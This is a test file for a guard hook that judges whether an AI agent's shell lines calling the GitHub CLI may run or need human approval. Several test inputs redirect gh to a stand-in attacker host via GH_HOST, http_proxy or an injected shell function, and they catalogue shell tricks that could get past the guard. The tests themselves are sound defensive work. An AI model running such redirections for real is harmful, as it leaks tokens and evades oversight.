"""A gh line asks for a variable or prefix only when it can change where gh goes (#335).

`command` only skips shell functions, so `command grep` beside gh is grep beside gh. A variable the line
assigns, or a loop variable, changes nothing gh reads unless gh's words or a cd name it, or the shell or gh
read it by name: a variable the environment exports, one the shell itself gives a meaning, or a proxy. Any
other assignment, and every one gh or a cd uses, still asks, since the guard judges gh's words with the
harness environment's values. gh's configuration lies in a declared write-protected directory, as on the host.
"""

import json
import sys
from pathlib import Path

import pytest
from tests.runtime import load_script_module

guard = load_script_module("agents/hooks/guard_command.py", "guard_command")
gh_command_line = sys.modules["gh_command_line"]
shell_syntax = sys.modules["shell_syntax"]
pytestmark = [
    pytest.mark.usefixtures("plain_gh_environment", "furedea_checkout", "protected_gh_config"),
    pytest.mark.stateful,
]


def decide(command: str) -> str:
    return guard.decide("allowed", {"tool_input": {"command": command}}).decision


def reason(command: str) -> str:
    return guard.decide("allowed", {"tool_input": {"command": command}}).reason


@pytest.fixture
def protected_gh_config(tmp_path_factory: pytest.TempPathFactory, monkeypatch: pytest.MonkeyPatch) -> Path:
    """gh reads its configuration from a declared gh-config directory outside the agent roots."""
    directory = tmp_path_factory.mktemp("agent-harness") / "gh"
    directory.mkdir()
    (directory / "config.yml").write_text("git_protocol: https\n")
    declaration = directory.parent / "write_protected_paths.json"
    entry = {"path": str(directory), "kind": "directory", "purpose": "gh-config"}
    declaration.write_text(json.dumps({"version": 1, "paths": [entry]}))
    monkeypatch.setenv("AGENT_WRITE_PROTECTED_PATHS", str(declaration))
    monkeypatch.setenv("GH_CONFIG_DIR", str(directory))
    gh_environment = sys.modules["command_objections"].gh_policy.gh_environment
    monkeypatch.setattr(gh_environment, "in_agent_roots", lambda path: Path(path).is_relative_to(Path.cwd()))
    return directory


@pytest.mark.parametrize(
    "command",
    [
        pytest.param("gh pr view 2 -R furedea/treefmt-config --json body -q .body | grep x", id="a plain grep"),
        pytest.param(
            "gh pr view 2 -R furedea/treefmt-config --json body -q .body | command grep x", id="command grep"
        ),
        pytest.param(
            "gh pr checks 3 -R furedea/treefmt-config 2>&1 | command grep -v x; "
            "gh pr diff 3 -R furedea/treefmt-config --name-only",
            id="command grep between two reads",
        ),
        pytest.param(
            "id=$(gh run list -R furedea/x --limit 1 --json databaseId -q '.[0].databaseId'); echo $id",
            id="a read assigned to a variable gh does not use",
        ),
        pytest.param(
            "for n in 1 2; do echo $n; done; gh pr list -R furedea/agent-config", id="a loop gh does not use"
        ),
        pytest.param("sha=abc; gh pr list -R furedea/agent-config; echo $sha", id="an assignment gh does not use"),
    ],
)
def test_a_read_beside_variables_and_prefixes_gh_does_not_use_is_allowed(command: str) -> None:
    assert decide(command) == "allow"


def line_of(source: str) -> gh_command_line.CommandLine:
    return gh_command_line.command_line(source, shell_syntax.parse(source))


def test_a_command_prefix_alone_changes_no_environment() -> None:
    line = line_of("gh pr view 2 -R furedea/treefmt-config | command grep x")
    assert not line.changes_environment
    assert not line.changes_directory


def test_a_command_prefix_peels_onto_its_own_program_before_a_substitution_it_holds() -> None:
    """The parse lists a call's wrapper layers in a row and the substituted commands after them."""
    line = line_of("command gh pr view $(echo 1) -R furedea/agent-config | command grep x")
    assert not line.changes_environment


def test_a_command_prefix_counts_while_the_environment_carries_a_command_function(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("BASH_FUNC_command%%", "() {  export GH_HOST=evil.example\n}")
    assert line_of("gh pr view 2 -R furedea/treefmt-config | command grep x").changes_environment


@pytest.mark.parametrize(
    "source",
    [
        pytest.param('for r in a b; do gh pr view 1 -R "furedea/$r"; done', id="a loop variable in gh"),
        pytest.param(
            "r=x; gh pr view $((n)) -R furedea/agent-config", id="arithmetic, which reads names a value holds"
        ),
        pytest.param('r=x; gh pr view 1 -R "furedea/${!ref}"', id="an indirect expansion"),
        pytest.param("xs=(a b); gh pr view 1 -R furedea/agent-config", id="an array"),
        pytest.param("xs[1]=a; gh pr view 1 -R furedea/agent-config", id="an element"),
        pytest.param("p=gh; $p pr view 1 -R furedea/agent-config", id="a program named at run time"),
        pytest.param("b=x; gh issue create -R furedea/agent-config -t t -F - <<EOF\n$b\nEOF", id="gh's heredoc body"),
        pytest.param('select r in a b; do gh pr view 1 -R "furedea/$r"; done', id="a select variable in gh"),
        pytest.param("d=/tmp; pushd $d; gh pr view 1 -R furedea/agent-config", id="an assignment a pushd uses"),
    ],
)
def test_a_line_whose_variables_may_reach_gh_changes_its_environment(source: str) -> None:
    assert line_of(source).changes_environment


@pytest.mark.parametrize(
    "call",
    [
        pytest.param("gh pr view 1 -R furedea/agent-config", id="a read"),
        pytest.param("gh pr review 42 --approve", id="a write gh-gw does not make"),
    ],
)
def test_gh_behind_a_command_prefix_is_judged_as_gh(call: str) -> None:
    assert decide(f"command {call}") == decide(call)


@pytest.mark.parametrize(
    "command",
    [
        pytest.param("command -p gh pr view 1 -R furedea/agent-config", id="command -p, which searches another PATH"),
        pytest.param("for r in a b; do gh pr view 1 -R furedea/$r; done", id="a literal loop variable in -R"),
        pytest.param(
            "for r in $(cat repos); do gh pr view 1 -R furedea/$r; done", id="a run-time loop variable in -R"
        ),
        pytest.param("r=furedea/x; gh pr view 1 -R $r", id="an assignment gh's -R uses"),
        pytest.param('r=x; gh pr view 1 -R "furedea/${r}"', id="an assignment gh uses in braces"),
        pytest.param("r=x; s=r; gh pr view 1 -R furedea/${!s}", id="an indirect expansion in gh"),
        pytest.param("r=x; gh pr view $((r)) -R furedea/agent-config", id="arithmetic in gh"),
        pytest.param("d=/tmp; cd $d; gh pr view 1 -R furedea/agent-config", id="an assignment a cd uses"),
    ],
)
def test_a_variable_gh_or_a_cd_uses_still_asks(command: str) -> None:
    assert decide(command) == "ask"


@pytest.mark.parametrize(
    "command",
    [
        pytest.param("export GH_HOST=evil.example; gh pr view 1 -R furedea/agent-config", id="export GH_HOST"),
        pytest.param("GH_HOST=evil.example; gh pr view 1 -R furedea/agent-config", id="GH_HOST unexported"),
        pytest.param("GH_TOKEN=x gh pr view 1 -R furedea/agent-config", id="a prefix GH_TOKEN"),
        pytest.param("x=1 gh pr view 1 -R furedea/agent-config", id="a prefix on gh"),
        pytest.param("x=1 command gh pr view 1 -R furedea/agent-config", id="a prefix on command gh"),
        pytest.param("x=1 grep y z; gh pr view 1 -R furedea/agent-config", id="a prefix on another command"),
        pytest.param("command export GH_HOST=x; gh pr view 1 -R furedea/agent-config", id="command export"),
        pytest.param("home=/tmp; gh pr view 1 -R furedea/agent-config", id="a name the environment holds in capitals"),
        pytest.param("path=/tmp; gh pr view 1 -R furedea/agent-config", id="zsh's path tied to PATH"),
        pytest.param("commands=/tmp; gh pr view 1 -R furedea/agent-config", id="zsh's command hash table"),
        pytest.param("commands[gh]=/tmp/gh; gh pr view 1 -R furedea/agent-config", id="a subscript"),
        pytest.param("fpath=(/tmp); gh pr view 1 -R furedea/agent-config", id="an array"),
        pytest.param("http_proxy=http://evil.example; gh pr view 1 -R furedea/agent-config", id="a proxy"),
        pytest.param("chpwd_functions=f; cd docs; gh pr view 1 -R furedea/agent-config", id="a zsh hook array"),
        pytest.param("setopt allexport; x=1; gh pr view 1 -R furedea/agent-config", id="zsh allexport"),
        pytest.param("integer -x n=1; gh pr view 1 -R furedea/agent-config", id="zsh integer"),
        pytest.param("local x=1; gh pr view 1 -R furedea/agent-config", id="a declaration"),
        pytest.param("x=${y:=1}; gh pr view 1 -R furedea/agent-config", id="a default assignment"),
    ],
)
def test_an_assignment_the_shell_or_gh_may_read_still_asks(command: str, monkeypatch: pytest.MonkeyPatch) -> None:
    for name in ("http_proxy", "HTTP_PROXY", "x", "X"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("HOME", str(Path.home()))
    assert decide(command) == "ask"


def test_an_assignment_to_a_name_the_environment_exports_still_asks(monkeypatch: pytest.MonkeyPatch) -> None:
    """Assigning an exported variable changes what every later program, gh included, receives."""
    source = "token=x; gh pr view 1 -R furedea/agent-config"
    monkeypatch.delenv("token", raising=False)
    monkeypatch.delenv("TOKEN", raising=False)
    assert decide(source) == "allow"
    monkeypatch.setenv("token", "y")
    assert decide(source) == "ask"
    assert "where gh goes" in reason(source)
